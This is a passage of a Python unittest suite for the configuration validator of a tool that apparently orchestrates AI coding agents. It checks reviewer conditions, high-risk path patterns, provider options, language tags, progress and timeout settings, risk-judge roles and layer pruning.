                self.assertIn("or null", problem)

    def test_config_implementation_max_parallel_validated(self):
        path = "implementation.max_parallel"
        for bad in (0, 9, "2", True):
            with self.subTest(value=bad):
                [problem] = self.validate_with(path, bad)
                self.assertTrue(problem.startswith(path + ": "), problem)
        for good in (1, 8, None):
            with self.subTest(value=good):
                self.assertEqual(self.validate_with(path, good), [])

    def test_config_implementation_hub_paths_validated(self):
        self.assertEqual(self.validate_with("implementation.hub_paths", ["docs/ja/**"]), [])
        [problem] = self.validate_with("implementation.hub_paths", [""])
        self.assertTrue(problem.startswith("implementation.hub_paths[0]: "), problem)


class TestReviewerConditions(IsolatedCase):
    """`reviewers[].when`, and what a panel of conditional reviewers needs."""

    ALWAYS = (
        "reviewers: at least one reviewer must run always; every reviewer is conditional "
        "(when: high-risk or when: paths)"
    )
    SQL: ClassVar[Dict[str, Any]] = {"paths": ["*.sql"]}
    NO_PATTERNS = (
        "optimization.high_risk_paths: no pattern in force, but reviewers[1] is when: high-risk "
        "and would never run; add patterns to high_risk_paths or extra_high_risk_paths"
    )

    def with_conditions(self, *conditions, **optimization):
        data = config_mod.default_config()
        # The two general seats: the conditions under test are set on them.
        data["reviewers"] = data["reviewers"][:2]
        for reviewer, when in zip(data["reviewers"], conditions, strict=False):
            if when is not None:
                reviewer["when"] = when
        data["optimization"].update(optimization)
        return config_mod.validate(data)

    def test_both_conditions_validate(self):
        self.assertEqual(self.with_conditions("always", "high-risk"), [])
        self.assertEqual(self.with_conditions(None, "High-Risk "), [])

    def test_an_unknown_condition_is_named(self):
        for value in ("sometimes", 1, "paths", ["*.sql"]):
            with self.subTest(value=value):
                self.assertIn(
                    "reviewers[1].when: must be one of always, high-risk, or a mapping with paths",
                    self.with_conditions(None, value),
                )

    def test_a_paths_mapping_validates(self):
        self.assertEqual(self.with_conditions(None, {"paths": ["*migrate*/*", "*.sql"]}), [])

    def test_a_mapping_takes_paths_only(self):
        cases = (
            ({}, "none"),
            ({"path": ["*.sql"]}, "path"),
            ({"paths": ["*.sql"], "x": 1}, "paths, x"),
        )
        for value, keys in cases:
            with self.subTest(value=value):
                self.assertIn(
                    "reviewers[1].when: a when mapping takes paths only (got keys: %s)" % keys,
                    self.with_conditions(None, value),
                )

    def test_paths_must_be_a_non_empty_list(self):
        for value in ("*.sql", [], None):
            with self.subTest(value=value):
                self.assertIn(
                    "reviewers[1].when.paths: must be a non-empty list of glob patterns",
                    self.with_conditions(None, {"paths": value}),
                )

    def test_every_pattern_must_be_a_non_empty_string(self):
        problems = self.with_conditions(None, {"paths": ["*.sql", 42, " "]})
        self.assertIn("reviewers[1].when.paths[1]: must be a non-empty string (got 42)", problems)
        self.assertIn("reviewers[1].when.paths[2]: must be a non-empty string (got ' ')", problems)
        self.assertNotIn("reviewers[1].when.paths[0]", " ".join(problems))

    def test_what_validation_refuses_is_what_reads_as_always(self):
        from orchestra import optimization as opt

        for value in ({}, {"paths": []}, {"paths": [""]}, {"paths": ["*.sql", 42]}, {"paths": "*.sql"}):
            with self.subTest(value=value):
                self.assertTrue(self.with_conditions(None, value))
                self.assertEqual(opt.reviewer_condition({"when": value}), "always")

    def test_a_panel_of_high_risk_and_path_scoped_reviewers_is_refused(self):
        self.assertIn(self.ALWAYS, self.with_conditions("high-risk", self.SQL))
        self.assertIn(self.ALWAYS, self.with_conditions(self.SQL, self.SQL))

    def test_a_path_scoped_reviewer_needs_no_high_risk_pattern(self):
        problems = self.with_conditions(None, self.SQL, high_risk_paths=[], extra_high_risk_paths=[])
        self.assertEqual(problems, [])

    def test_a_high_risk_reviewer_beside_it_still_needs_one(self):
        data = config_mod.default_config()
        data["reviewers"].append(dict(data["reviewers"][0], id="db", when=self.SQL))
        data["reviewers"][1]["when"] = "high-risk"
        data["optimization"]["high_risk_paths"] = []
        self.assertIn(self.NO_PATTERNS, config_mod.validate(data))

    def test_make_reviewer_writes_the_mapping(self):
        reviewer = config_mod.make_reviewer("db", "mock", None, "database", paths=["*migrate*/*", "*.sql"])
        self.assertEqual(reviewer["when"], {"paths": ["*migrate*/*", "*.sql"]})
        self.assertNotIn("when", config_mod.make_reviewer("gen", "mock", None, when="always"))

    def test_every_reviewer_conditional_is_refused(self):
        self.assertIn(self.ALWAYS, self.with_conditions("high-risk", "high-risk"))

    def test_a_conditional_reviewer_needs_a_pattern(self):
        self.assertIn(self.NO_PATTERNS, self.with_conditions(None, "high-risk", high_risk_paths=[]))

    def test_an_extra_pattern_is_a_pattern(self):
        problems = self.with_conditions(
            None, "high-risk", high_risk_paths=[], extra_high_risk_paths=["*/providers/*"]
        )
        self.assertEqual(problems, [])

    def test_no_patterns_without_a_conditional_reviewer_stays_allowed(self):
        self.assertEqual(self.with_conditions(None, None, high_risk_paths=[]), [])

    def test_extra_high_risk_paths_is_validated_like_high_risk_paths(self):
        problems = self.with_conditions(extra_high_risk_paths="*/providers/*")
        self.assertIn(
            "optimization.extra_high_risk_paths: must be a list of glob patterns or null (use [] for none)",
            problems,
        )
        problems = self.with_conditions(extra_high_risk_paths=[""])
        self.assertIn("optimization.extra_high_risk_paths[0]: must be a non-empty string (got '')", problems)

    def test_extra_high_risk_paths_ships_empty(self):
        self.assertEqual(config_mod.default_config()["optimization"]["extra_high_risk_paths"], [])

    def test_the_extra_patterns_are_added_to_the_list_in_force(self):
        from orchestra import optimization as opt

        self.assertEqual(
            opt.risk_patterns({"high_risk_paths": ["*auth*"], "extra_high_risk_paths": ["*/providers/*"]}),
            ["*auth*", "*/providers/*"],
        )
        added = opt.risk_patterns({"extra_high_risk_paths": ["*/providers/*"]})
        self.assertEqual(added, [*opt.DEFAULT_HIGH_RISK_PATHS, "*/providers/*"])

    def test_a_project_list_replaces_a_global_one(self):
        """Like every list between the layers: a project that sets it
        discards the global value rather than adding to it."""
        data = config_mod.default_config()
        data["optimization"]["extra_high_risk_paths"] = ["*/global/*"]
        config_mod.write_config_file(config_mod.global_config_path(), data)
        self.write(
            ".dev-orchestra.yaml",
            'version: 1\noptimization:\n  extra_high_risk_paths: ["*/providers/*"]\n',
        )
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.optimization_settings()["extra_high_risk_paths"], ["*/providers/*"])


class TestRoleOptions(IsolatedCase):
    def test_valid_options_pass(self):
        data = config_mod.default_config()
        data["implementer"]["options"] = {"permission_mode": "bypassPermissions"}
        problems = [p for p in config_mod.validate(data) if "options" in p]
        self.assertEqual(problems, [])

    def test_options_are_validated_against_the_provider(self):
        data = config_mod.default_config()
        data["implementer"]["options"] = {"sandbox": "workspace-write"}  # a codex key
        self.assertTrue(any("not understood by the claude provider" in p for p in config_mod.validate(data)))

    def test_non_mapping_options_are_rejected(self):
        data = config_mod.default_config()
        data["implementer"]["options"] = ["--permission-mode"]
        self.assertTrue(any("options must be a mapping" in p for p in config_mod.validate(data)))

    def test_options_are_validated_on_a_role_that_names_no_model(self):
        """Omitting `model` is how you let a CLI pick its own, and the model
        checks return early -- which used to skip the option checks with them.
        A typo in a sandbox policy passed `config validate` and was found at
        run time instead."""
        data = config_mod.default_config()
        data["implementer"] = {"provider": "codex", "options": {"sandbox": "nonsense"}}
        self.assertTrue(any("options.sandbox" in p for p in config_mod.validate(data)))

    def test_reviewer_options_are_validated_too(self):
        data = config_mod.default_config()
        data["reviewers"][1]["options"] = {"sandbox": "nonsense"}
        self.assertTrue(any("options.sandbox" in p for p in config_mod.validate(data)))

    def test_absent_options_need_no_provider_lookup(self):
        # The common case must not consult an adapter at all. An effort does, for its levels.
        data = config_mod.default_config()
        for reviewer in data["reviewers"]:
            reviewer["model"].pop("effort", None)
        original = providers.get_provider
        providers.get_provider = lambda *a, **k: self.fail("provider was consulted")
        try:
            self.assertEqual(config_mod.validate(data), [])
        finally:
            providers.get_provider = original


class TestReviewerManagement(IsolatedCase):
    def test_add_reviewer(self):
        data = config_mod.default_config()
        reviewer = config_mod.make_reviewer("codex-security", "codex", "recommended-coding", "security")
        config_mod.add_reviewer(data, reviewer)
        self.assertEqual([r["id"] for r in data["reviewers"]][-1], "codex-security")
        self.assertEqual(config_mod.validate(data), [])

    def test_add_duplicate_reviewer_id_raises(self):
        data = config_mod.default_config()
        with self.assertRaises(config_mod.ConfigError):
            config_mod.add_reviewer(data, config_mod.make_reviewer("claude-general", "claude", "opus"))

    def test_remove_reviewer_by_id_role_and_position(self):
        data = config_mod.default_config()
        config_mod.add_reviewer(data, config_mod.make_reviewer("codex-security", "codex", None, "security"))

        _, removed = config_mod.remove_reviewer(data, "codex-security")
        self.assertEqual(removed["id"], "codex-security")

        _, removed = config_mod.remove_reviewer(data, "2")
        self.assertEqual(removed["id"], "codex-general")

        _, removed = config_mod.remove_reviewer(data, "general")
        self.assertEqual(removed["id"], "claude-general")
        self.assertEqual([r["id"] for r in data["reviewers"]], ["claude-security", "claude-test"])

    def test_remove_ambiguous_role_raises_with_guidance(self):
        data = config_mod.default_config()
        with self.assertRaises(config_mod.ConfigError) as ctx:
            config_mod.remove_reviewer(data, "general")
        self.assertIn("remove by id instead", str(ctx.exception))

    def test_remove_missing_reviewer_raises(self):
        with self.assertRaises(config_mod.ConfigError):
            config_mod.remove_reviewer(config_mod.default_config(), "ghost")

    def test_suggested_ids_do_not_collide(self):
        data = config_mod.default_config()
        first = config_mod.suggest_reviewer_id(data, "codex", "security")
        config_mod.add_reviewer(data, config_mod.make_reviewer(first, "codex", None, "security"))
        second = config_mod.suggest_reviewer_id(data, "codex", "security")
        self.assertNotEqual(first, second)
        self.assertEqual(second, "codex-security-2")


class TestPathEditing(IsolatedCase):
    def test_set_and_get_nested_path(self):
        data = config_mod.default_config()
        config_mod.set_path(data, "implementer.model.family", "sonnet")
        self.assertEqual(config_mod.get_path(data, "implementer.model.family"), "sonnet")

    def test_set_indexed_path(self):
        data = config_mod.default_config()
        config_mod.set_path(data, "reviewers[1].role", "security")
        self.assertEqual(data["reviewers"][1]["role"], "security")

    def test_get_missing_path_returns_default(self):
        self.assertEqual(config_mod.get_path({}, "a.b.c", "fallback"), "fallback")

    def test_coerce_scalar_types(self):
        self.assertEqual(config_mod.coerce_scalar("3"), 3)
        self.assertIs(config_mod.coerce_scalar("true"), True)
        self.assertEqual(config_mod.coerce_scalar("opus"), "opus")
        self.assertEqual(config_mod.coerce_scalar("[a, b]"), ["a", "b"])


class TestLanguage(IsolatedCase):
    """``language.reply`` and ``language.rewrite`` (#254)."""

    def problems(self, language):
        data = config_mod.default_config()
        data["language"] = language
        return config_mod.validate(data)

    def test_language_validation(self):
        for tag in ("ja", "JA", "zh-TW", "zh-Hant-TW", "ko", "en", "en-GB", "sr-Latn", "tlh", None):
            self.assertEqual(self.problems({"reply": tag}), [], tag)
        for tag in ("japanese", "j", "日本語", "ja_JP", "ja-", "-ja", "", 1, ["ja"]):
            self.assertEqual(
                self.problems({"reply": tag}),
                ["language.reply: must be a language tag such as ja, zh-TW, ko or en, or null"],
                tag,
            )
        # A bare `no` in a file is YAML's false; the message says how to keep the tag (#281).
        for value, shown in ((False, "false"), (True, "true")):
            self.assertEqual(
                self.problems({"reply": value}),
                [
                    "language.reply: must be a language tag such as ja, zh-TW, ko or en, or null "
                    '(got %s: quote a tag such as "no" to keep it a string)' % shown
                ],
            )
        for rewrite in (True, False, None):
            self.assertEqual(self.problems({"reply": "ja", "rewrite": rewrite}), [], rewrite)
        for rewrite in ("false", 0, 1, "no"):
            self.assertEqual(
                self.problems({"rewrite": rewrite}),
                ["language.rewrite: must be true or false, or null"],
                rewrite,
            )
        self.assertEqual(self.problems("ja"), ["language: must be a mapping"])
        self.assertEqual(self.problems(None), [])

    def test_language_settings_fill_in_and_normalise(self):
        settings = config_mod.language_settings_of
        self.assertEqual(settings({}), {"reply": None, "rewrite": True})
        self.assertEqual(settings({"language": None}), {"reply": None, "rewrite": True})
        self.assertEqual(settings({"language": {"reply": "JA"}}), {"reply": "ja", "rewrite": True})
        self.assertEqual(settings({"language": {"reply": "ZH-TW"}})["reply"], "zh-TW")
        self.assertEqual(settings({"language": {"reply": "japanese"}})["reply"], None)
        self.assertEqual(settings({"language": {"reply": "ko", "rewrite": None}})["rewrite"], True)
        self.assertEqual(settings({"language": {"reply": "ko", "rewrite": False}})["rewrite"], False)
        # Only an explicit false turns the check off; an invalid value does not.
        self.assertEqual(settings({"language": {"rewrite": "false"}})["rewrite"], True)
        self.assertEqual(config_mod.load(self.project).language_settings(), {"reply": None, "rewrite": True})

    def test_a_project_null_undoes_a_global_reply_language(self):
        global_path = config_mod.global_config_path()
        os.makedirs(os.path.dirname(global_path), exist_ok=True)
        config_mod.write_config_file(global_path, {"version": 1, "language": {"reply": "ja"}}, "global")
        self.write(".dev-orchestra.yaml", "version: 1\nlanguage:\n  reply: null\n")
        loaded = config_mod.load(self.project)
        self.assertIsNone(loaded.language_settings()["reply"])
        self.assertEqual(loaded.layer_of("language.reply"), "project")
        # Only that key: any other null still keeps the value below.
        merged = config_mod.deep_merge(
            {"language": {"reply": "ja", "rewrite": False}, "workspace": {"dir": "w"}},
            {"language": {"reply": None, "rewrite": None}, "workspace": {"dir": None}},
        )
        self.assertEqual(merged, {"language": {"reply": None, "rewrite": False}, "workspace": {"dir": "w"}})


class TestProgress(IsolatedCase):
    """``progress.updates``, ``interval_seconds`` and ``quiet_notice_seconds`` (#330)."""

    def problems(self, progress):
        data = config_mod.default_config()
        data["progress"] = progress
        return config_mod.validate(data)

    def test_the_defaults_are_todays_behaviour(self):
        self.assertEqual(
            config_mod.default_config()["progress"],
            {"updates": "auto", "interval_seconds": 180, "wait_seconds": None, "quiet_notice_seconds": 600},
        )
        self.assertEqual(
            config_mod.load(self.project).progress_settings(), config_mod.Progress("auto", 180, 600, 180)
        )

    def test_updates_takes_true_false_or_auto(self):
        for value in (True, False, "auto", "AUTO", " Auto", None):
            self.assertEqual(self.problems({"updates": value}), [], value)
        for value in ("yes", "on", "true", 1, 0, "", ["auto"]):
            self.assertEqual(
                self.problems({"updates": value}),
                ["progress.updates: must be true, false or auto, or null"],
                value,
            )

    def test_the_interval_is_bounded(self):
        for value in (30, 180, 3600, None):
            self.assertEqual(self.problems({"interval_seconds": value}), [], value)
        problem = "progress.interval_seconds: must be an integer from 30 to 3600 or null"
        for value in (29, 3601, 0, -1, True, "180", 180.0):
            self.assertEqual(self.problems({"interval_seconds": value}), [problem], value)

    def test_the_quiet_notice_is_zero_or_a_number_of_seconds(self):
        for value in (0, 1, 600, 10**9, None):
            self.assertEqual(self.problems({"quiet_notice_seconds": value}), [], value)
        problem = "progress.quiet_notice_seconds: must be a non-negative integer or null (0 = off)"
        for value in (-1, True, False, "600", 600.0):
            self.assertEqual(self.problems({"quiet_notice_seconds": value}), [problem], value)
        self.assertEqual(
            self.problems({"quiet_notice_seconds": 10**9 + 1}),
            ["progress.quiet_notice_seconds: must be 1000000000 or less"],
        )

    def test_progress_must_be_a_mapping(self):
        for value in ("auto", 3, [], True):
            self.assertEqual(self.problems(value), ["progress: must be a mapping"], value)
        self.assertEqual(self.problems(None), [])

    def test_the_updates_mode(self):
        cases = [
            (True, "on"),
            (False, "off"),
            ("auto", "auto"),
            ("AUTO", "auto"),
            (None, "auto"),
            # Anything validate refuses is the default, not its truth value.
            ("yes", "auto"),
            ("false", "auto"),
            (1, "auto"),
            (0, "auto"),
        ]
        for value, mode in cases:
            with self.subTest(value=value):
                self.assertEqual(config_mod.progress_updates_mode(value), mode)

    def test_the_reader_falls_back_to_the_defaults(self):
        for text in (
            "progress:\n",
            "progress: 3\n",
            "progress:\n  updates: maybe\n  interval_seconds: 29\n  quiet_notice_seconds: -1\n",
            "progress:\n  interval_seconds: 3601\n  quiet_notice_seconds: true\n",
            'progress:\n  interval_seconds: "60"\n  quiet_notice_seconds: 1000000001\n',
        ):
            self.write(".dev-orchestra.yaml", "version: 1\n" + text)
            loaded = config_mod.load(self.project, validate_result=False)
            with self.subTest(text=text):
                self.assertEqual(loaded.progress_settings(), config_mod.Progress("auto", 180, 600, 180))
        self.write(
            ".dev-orchestra.yaml",
            "version: 1\nprogress:\n  updates: false\n  interval_seconds: 30\n  quiet_notice_seconds: 0\n",
        )
        self.assertEqual(
            config_mod.load(self.project).progress_settings(), config_mod.Progress("off", 30, 0, 540)
        )
        self.write(
            ".dev-orchestra.yaml", "version: 1\nprogress:\n  updates: true\n  interval_seconds: 3600\n"
        )
        self.assertEqual(
            config_mod.load(self.project).progress_settings(), config_mod.Progress("on", 3600, 600, 570)
        )

    def test_a_project_block_merges_over_the_global_one(self):
        global_path = config_mod.global_config_path()
        os.makedirs(os.path.dirname(global_path), exist_ok=True)
        config_mod.write_config_file(
            global_path, {"version": 1, "progress": {"interval_seconds": 60}}, "global"
        )
        self.write(".dev-orchestra.yaml", "version: 1\nprogress:\n  quiet_notice_seconds: 30\n")
        self.assertEqual(
            config_mod.read_config_file(os.path.join(self.project, ".dev-orchestra.yaml"))["progress"],
            {"quiet_notice_seconds": 30},
        )
        self.assertEqual(
            config_mod.load(self.project).progress_settings(), config_mod.Progress("auto", 60, 30, 60)
        )


class TestImplementationSettings(IsolatedCase):
    """``implementation.max_parallel`` and ``hub_paths``, read leniently."""

    DEFAULT = config_mod.Implementation(2, ["CHANGELOG*", "**/CHANGELOG*"])

    def test_the_reader_falls_back_to_the_defaults(self):
        for block in (
            None,
            3,
            {},
            {"max_parallel": 0, "hub_paths": "CHANGELOG.md"},
            {"max_parallel": 9, "hub_paths": [""]},
            {"max_parallel": True, "hub_paths": [3]},
            {"max_parallel": "2", "hub_paths": None},
        ):
            with self.subTest(block=block):
                self.assertEqual(
                    config_mod.implementation_settings_of({"implementation": block}), self.DEFAULT
                )
        self.assertEqual(
            config_mod.implementation_settings_of({"implementation": {"max_parallel": 8, "hub_paths": []}}),
            config_mod.Implementation(8, []),
        )

    def test_the_loaded_config_reads_the_same(self):
        self.write(
            ".dev-orchestra.yaml",
            "version: 1\nimplementation:\n  max_parallel: 3\n  hub_paths: [docs/index.md]\n",
        )
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.implementation_settings(), config_mod.Implementation(3, ["docs/index.md"]))
        self.assertEqual(loaded.implementation_settings(), config_mod.implementation_settings_of(loaded.data))
        self.write(".dev-orchestra.yaml", "version: 1\nimplementation:\n  max_parallel: 99\n")
        loaded = config_mod.load(self.project, validate_result=False)
        self.assertEqual(loaded.implementation_settings(), self.DEFAULT)


class TestRunTimeout(IsolatedCase):
    """``run.timeout_seconds.<role>``, the total deadline of one `run` (#258)."""

    def write_global(self, text):
        path = config_mod.global_config_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as handle:
            handle.write("version: 1\n" + text)

    def problems(self, run):
        data = config_mod.default_config()
        data["run"] = run
        return config_mod.validate(data)

    def test_run_timeout_defaults_per_role(self):
        loaded = config_mod.load(self.project)
        for role in config_mod.KNOWN_ROLES:
            expected = 3600 if role == "implementer" else 1800
            self.assertEqual(config_mod.run_timeout(loaded, role), (expected, "default"), role)
        self.assertEqual(loaded.review_settings()["timeout_seconds"], 1800)

    def test_run_timeout_project_overrides_global(self):
        self.write_global("run:\n  timeout_seconds:\n    implementer: 5000\n    architect: 900\n")
        self.write(".dev-orchestra.yaml", "version: 1\nrun:\n  timeout_seconds:\n    implementer: 4000\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(config_mod.run_timeout(loaded, "implementer"), (4000, "project"))
        self.assertEqual(config_mod.run_timeout(loaded, "architect"), (900, "global"))
        self.assertEqual(config_mod.run_timeout(loaded, "review_fixer"), (1800, "default"))
        self.assertEqual(loaded.layer_of("run.timeout_seconds.implementer"), "project")
        self.assertEqual(loaded.layer_of("run.timeout_seconds.architect"), "global")
        # A null in a file keeps what is below it, and reads as that.
        self.write(".dev-orchestra.yaml", "version: 1\nrun:\n  timeout_seconds:\n    architect: null\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(config_mod.run_timeout(loaded, "architect"), (900, "global"))

    def test_run_timeout_refuses_bad_values(self):
        message = "run.timeout_seconds.architect: must be a positive integer"
        for value in (0, -1, True, 1.5, "900", None):
            with self.subTest(value=value):
                self.assertEqual(self.problems({"timeout_seconds": {"architect": value}}), [message])
        unknown = (
            "run.timeout_seconds.reviewer: unknown role "
            "(known: orchestrator, architect, implementer, review_fixer, risk_judge, units_judge)"
        )
        self.assertEqual(self.problems({"timeout_seconds": {"reviewer": 900}}), [unknown])
        self.assertEqual(self.problems(3), ["run: must be a mapping"])
        for timeouts in (900, None):
            with self.subTest(timeouts=timeouts):
                self.assertEqual(
                    self.problems({"timeout_seconds": timeouts}),
                    ["run.timeout_seconds: must be a mapping of role to seconds"],
                )
        # An invalid value the files hold reads as the default where nothing validates.
        self.write(".dev-orchestra.yaml", "version: 1\nrun:\n  timeout_seconds:\n    architect: 0\n")
        loaded = config_mod.load(self.project, validate_result=False)
        self.assertEqual(config_mod.run_timeout(loaded, "architect"), (1800, "default"))
        with self.assertRaises(config_mod.ConfigError):
            config_mod.load(self.project)

    def test_run_timeout_lowest_accepted_value_passes(self):
        self.assertEqual(self.problems({"timeout_seconds": dict.fromkeys(config_mod.KNOWN_ROLES, 1)}), [])
        self.assertEqual(self.problems({"timeout_seconds": {}}), [])
        self.assertEqual(self.problems({}), [])

    def test_run_timeout_is_not_governed(self):
        self.fake_clis(claude=True, codex=True)
        self.write_global("preset: fast\nrun:\n  timeout_seconds:\n    architect: 900\n")
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.preset, "fast")
        self.assertEqual(config_mod.run_timeout(loaded, "architect"), (900, "global"))
        self.assertFalse(any("not fitted" in note for note in loaded.preset_notes), loaded.preset_notes)


class TestRiskJudgeConfig(IsolatedCase):
    """``optimization.risk_judge`` and the top-level ``risk_judge`` role (#403)."""

    ROLE: ClassVar[Dict[str, Any]] = {"provider": "claude", "model": {"family": "haiku", "version": "latest"}}

    def problems(self, mode=None, role=None):
        data = config_mod.default_config()
        data["optimization"]["risk_judge"] = mode
        if role is not None:
            data["risk_judge"] = role
        return config_mod.validate(data)

    def test_defaults_add_no_role_and_read_rules(self):
        data = config_mod.default_config()
        self.assertEqual(data["optimization"]["risk_judge"], "rules")
        self.assertNotIn("risk_judge", data)
        self.assertNotIn("risk_judge", config_mod.KNOWN_ROLES)
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.risk_judge_mode(), "rules")
        self.assertIsNone(loaded.risk_judge_spec())
        self.assertEqual(config_mod.run_timeout(loaded, "risk_judge"), (180, "default"))

    def test_risk_judge_mode_values(self):
        for mode in ("rules", None):
            with self.subTest(mode=mode):
                self.assertEqual(self.problems(mode), [])
        self.assertEqual(self.problems("record", self.ROLE), [])
        for mode in ("ai-escalate", "ai"):
            with self.subTest(mode=mode):
                self.assertEqual(
                    self.problems(mode, self.ROLE),
                    [
                        "optimization.risk_judge: %s is not available yet (stage 1 accepts rules, record)"
                        % mode
                    ],
                )
        [line] = self.problems(False)
        self.assertIn("write `rules`", line)
        [line] = self.problems("Record", self.ROLE)
        self.assertIn("must be one of rules, record, or null", line)
        self.assertNotIn("write `rules`", line)

    def test_an_unquoted_off_is_refused_with_the_hint(self):
        self.write(".dev-orchestra.yaml", "version: 1\noptimization:\n  risk_judge: off\n")
        loaded = config_mod.load(self.project, validate_result=False)
        self.assertEqual(loaded.risk_judge_mode(), "rules")
        problems = config_mod.validate_loaded(loaded)
        self.assertTrue(any("write `rules`" in p for p in problems), problems)

    def test_record_without_role_is_a_problem(self):
        self.assertEqual(
            self.problems("record"),
            [
                "optimization.risk_judge: record needs a risk_judge role "
                "(set risk_judge.provider and risk_judge.model)"
            ],
        )

    def test_the_role_is_checked_as_a_role(self):
        self.assertEqual(self.problems("rules", self.ROLE), [])
        problems = self.problems("record", {"model": self.ROLE["model"]})
        self.assertIn("risk_judge: provider is required", problems)
        self.assertEqual(
            self.problems("record", "claude"), ["risk_judge: must be a mapping with provider and model"]
        )
        tiered = dict(self.ROLE, model_tiers={"light": {"model": {"family": "sonnet", "version": "latest"}}})
        self.assertEqual(
            self.problems("record", tiered),
            ["risk_judge.model_tiers: not supported; the judge runs one model"],
        )

    def test_the_role_and_its_timeout_are_known_keys(self):
        layer = {
            "risk_judge": dict(self.ROLE, options={"effort": "low"}),
            "run": {"timeout_seconds": {"risk_judge": 60}},
            "optimization": {"risk_judge": "record"},
            "budgets": {"risk_judge": 2},
        }
        self.assertEqual(config_validation.unknown_keys(layer), [])

    def test_mode_and_spec_read_from_the_files(self):
        self.write(
            ".dev-orchestra.yaml",
            "version: 1\noptimization:\n  risk_judge: record\n"
            "risk_judge:\n  provider: claude\n  model:\n    family: haiku\n    version: latest\n"
            "run:\n  timeout_seconds:\n    risk_judge: 90\n",
        )
        loaded = config_mod.load(self.project)
        self.assertEqual(loaded.risk_judge_mode(), "record")
        self.assertEqual((loaded.risk_judge_spec() or {}).get("provider"), "claude")
        self.assertEqual(config_mod.run_timeout(loaded, "risk_judge"), (90, "project"))

    def test_run_timeout_accepts_risk_judge(self):
        data = config_mod.default_config()
        data["run"]["timeout_seconds"]["risk_judge"] = 60
        self.assertEqual(config_mod.validate(data), [])
        data["run"]["timeout_seconds"]["risk_judge"] = 0
        self.assertEqual(
            config_mod.validate(data), ["run.timeout_seconds.risk_judge: must be a positive integer"]
        )

    def test_risk_judge_role_is_a_read_only_seat(self):
        self.write(
            ".dev-orchestra.yaml",
            "version: 1\nrisk_judge:\n  provider: claude\n  model:\n    family: haiku\n    version: latest\n"
            '  options:\n    args: ["--add-dir", "x"]\n',
        )
        loaded = config_mod.load(self.project)
        labels = [seat.label for seat in config_mod.read_only_seats(loaded.data)]
        self.assertIn("risk_judge", labels)
        self.assertEqual(list(policy_mod.project_raw_arg_refusals(loaded)), ["risk_judge"])

    def test_a_provider_only_the_judge_uses_is_referenced(self):
        data = {"risk_judge": {"provider": "judge-cli", "model": {"family": "small"}}}
        self.assertEqual(config_mod.referenced_providers(data), ["judge-cli"])

    def test_role_blocks_are_the_run_roles_then_the_judge(self):
        self.assertEqual(config_mod.ROLE_BLOCKS, (*config_mod.KNOWN_ROLES, "risk_judge", "units_judge"))
        self.assertEqual(sorted(config_mod.ROLE_TIMEOUT_DEFAULTS), sorted(config_mod.ROLE_BLOCKS))
        # The default configuration's deadlines stay the run roles' alone.
        self.assertNotIn("risk_judge", config_mod.default_config()["run"]["timeout_seconds"])

    def test_ledger_budget_is_shown_only_once_used(self):
        from orchestra import ledger as ledger_mod

        self.assertEqual(ledger_mod.DEFAULT_BUDGETS["risk_judge"], 4)
        self.assertIn("risk_judge", ledger_mod.BUDGETED_STAGES)
        book = ledger_mod.Ledger(self.cli_workspace(), dict(ledger_mod.DEFAULT_BUDGETS))
        self.assertNotIn("risk_judge", book.summary()["budgets"])
        book.consume("risk_judge")
        self.assertEqual(book.summary()["budgets"]["risk_judge"], {"used": 1, "limit": 4, "remaining": 3})


class TestPruneLayer(IsolatedCase):
    """`prune_layer` drops what a layer's base already says: the setup wizard
    saves only what differs from the preset's fit."""

    def test_a_leaf_equal_to_the_base_is_dropped(self):
        base = {"optimization": {"low_risk_max_files": 5, "low_risk_max_lines": 150}}
        layer = {"version": 1, "optimization": {"low_risk_max_files": 5, "low_risk_max_lines": 50}}
        pruned, dropped = config_mod.prune_layer(layer, base)
        self.assertEqual(pruned, {"version": 1, "optimization": {"low_risk_max_lines": 50}})
        self.assertEqual(dropped, [{"setting": "optimization.low_risk_max_files", "value": 5}])

    def test_a_list_is_dropped_only_when_it_matches_whole(self):
        base = {"review": {"exclude": ["a", "b"]}}
        same, _ = config_mod.prune_layer({"version": 1, "review": {"exclude": ["a", "b"]}}, base)
        self.assertEqual(same, {"version": 1})
        edited, _ = config_mod.prune_layer({"version": 1, "review": {"exclude": ["a", "c"]}}, base)
        self.assertEqual(edited, {"version": 1, "review": {"exclude": ["a", "c"]}})

    def test_a_mapping_emptied_by_its_children_goes_with_them(self):
        base = {"review": {"design": {"enabled": False}}}
        pruned, _ = config_mod.prune_layer({"version": 1, "review": {"design": {"enabled": False}}}, base)
        self.assertEqual(pruned, {"version": 1})

    def test_an_explicit_design_switch_off_is_kept_over_the_default(self):
        """`false` used to equal the default and be pruned; it is now a choice."""
        base = config_mod.default_config()
        layer = {"version": 1, "review": {"design": {"enabled": False}}}
        pruned, _ = config_mod.prune_layer(layer, base)
        self.assertEqual(pruned, layer)
        same, _ = config_mod.prune_layer({"version": 1, "review": {"design": {"enabled": True}}}, base)
        self.assertEqual(same, {"version": 1})

    def test_a_key_the_base_does_not_mention_is_kept(self):
        base = config_mod.default_config()
        layer = dict(config_mod.default_config())
        layer["implementer"] = dict(layer["implementer"], options={"permission_mode": "acceptEdits"})
        pruned, _ = config_mod.prune_layer(layer, base)
        self.assertEqual(pruned["implementer"], {"options": {"permission_mode": "acceptEdits"}})

    def test_the_default_panel_is_dropped_like_any_other_list(self):
        pruned, _ = config_mod.prune_layer(config_mod.default_config(), config_mod.default_config())
        self.assertEqual(pruned, {"version": config_mod.CONFIG_VERSION})

    def test_version_survives_and_is_supplied(self):
        kept, _ = config_mod.prune_layer({"version": 0}, config_mod.default_config())
        self.assertEqual(kept, {"version": 0})
        kept, _ = config_mod.prune_layer({"version": 1}, config_mod.default_config())
        self.assertEqual(kept, {"version": 1}, "an existing file keeps its own version")
        supplied, _ = config_mod.prune_layer({}, config_mod.default_config())
        self.assertEqual(supplied, {"version": 1}, "no v2 mark on a file that does not need one (R6)")
        roles_block = {"architect": {"provider": "mock"}}
        with_roles, _ = config_mod.prune_layer({"roles": roles_block}, config_mod.default_config())
        self.assertEqual(with_roles, {"roles": roles_block, "version": 2})


class TestPaths(IsolatedCase):
    def test_env_override_wins(self):
        explicit = os.path.join(self.tmp, "explicit.yaml")
